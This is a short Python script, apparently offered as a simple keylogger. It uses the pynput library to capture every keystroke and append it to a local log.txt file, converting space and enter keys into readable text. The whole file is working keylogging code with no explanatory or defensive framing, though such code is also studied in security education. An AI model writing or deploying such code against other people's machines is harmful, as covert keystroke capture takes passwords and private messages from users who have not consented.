from pynput.keyboard import Listener

def keylogger(key):
    letter = str(key)
    letter = letter.replace("'", "")
    
    if letter == "Key.space":
        letter = " "
    elif letter == "Key.enter":
        letter = "\n"
        
    with open("log.txt", "a") as file: 
        file.write(letter)

with Listener(on_press = keylogger) as klgr:
    klgr.join()